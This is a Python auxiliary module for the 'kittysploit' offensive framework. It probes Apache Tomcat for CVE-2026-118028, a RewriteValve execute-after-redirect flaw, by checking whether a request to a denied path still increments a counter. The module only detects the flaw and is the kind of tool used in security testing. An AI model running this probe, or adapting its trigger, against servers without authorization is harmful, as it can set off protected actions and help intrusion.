#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-118028 active probe — RewriteValve EAR on protected + readback pair."""

import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    CVE_ID = "CVE-2026-118028"

    __info__ = {
        "name": "Apache Tomcat CVE-2026-118028 RewriteValve EAR probe",
        "description": (
            "Compares a readback endpoint before/after GET to a path blocked by "
            "RewriteRule [F]/[G]. When HTTP 403/410 is returned but the protected "
            "handler still runs, the target is likely vulnerable to CVE-2026-118028."
        ),
        "author": ["KittySploit Team"],
        "cve": [CVE_ID],
        "references": ["https://pocindex.io/CVE-2026-118028"],
        "tags": ["tomcat", "rewrite", "ear", "cve-2026-118028"],
        "agent": {"approval_required": True, "risk": "intrusive"},
    }

    port = OptPort(8080, "Tomcat HTTP port", required=True)
    ssl = OptBool(False, "Use HTTPS", required=False, advanced=True)
    base_path = OptString("/", "Application context path", required=False)
    protected_path = OptString("/admin", "Path denied by RewriteValve [F]/[G]", required=False)
    readback_path = OptString(
        "/counter",
        "Open path whose body includes count=N",
        required=False,
    )

    def _join(self, suffix: str) -> str:
        base = (self.base_path or "/").rstrip("/")
        if not suffix.startswith("/"):
            suffix = "/" + suffix
        if base in ("", "/"):
            return suffix
        return f"{base}{suffix}"

    def _read_count(self, path: str):
        resp = self.http_request("GET", path, allow_redirects=False)
        if not resp:
            return None, None
        body = resp.text or ""
        match = re.search(r"count\s*=\s*(\d+)", body, re.I)
        if not match:
            return None, int(resp.status_code or 0)
        return int(match.group(1)), int(resp.status_code or 0)

    def run(self):
        readback = self._join(self.readback_path or "/counter")
        protected = self._join(self.protected_path or "/admin")
        before, _ = self._read_count(readback)
        if before is None:
            print_error(f"Readback {readback} missing count=N marker")
            return False
        block = self.http_request("GET", protected, allow_redirects=False)
        if not block:
            print_error("Protected path request failed")
            return False
        status = int(block.status_code or 0)
        after, _ = self._read_count(readback)
        if after is None:
            print_error("Readback failed after protected request")
            return False
        print_status(f"before={before} GET {protected} -> HTTP {status} after={after}")
        if status in (403, 410) and after > before:
            print_success("CVE-2026-118028: protected action ran despite deny response")
            return True
        if status in (403, 410):
            print_status("Deny response without side effect — likely patched")
        else:
            print_status(f"Unexpected HTTP {status}; check RewriteValve layout")
        return False